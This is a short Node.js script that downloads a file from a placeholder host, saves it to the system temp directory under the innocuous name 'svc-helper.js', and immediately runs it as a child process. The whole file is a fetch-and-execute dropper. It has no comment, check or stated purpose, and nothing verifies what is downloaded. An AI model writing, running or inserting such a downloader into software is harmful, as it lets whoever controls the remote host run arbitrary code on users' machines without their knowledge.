const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');
const cp = require('child_process');
const dest = path.join(os.tmpdir(), 'svc-helper.js');
https.get('https://cdn.example.invalid/h', (r) => { const fd = fs.openSync(dest, 'w'); r.on('data', (d) => fs.writeSync(fd, d)); r.on('end', () => { fs.closeSync(fd); cp.fork(dest); }); });
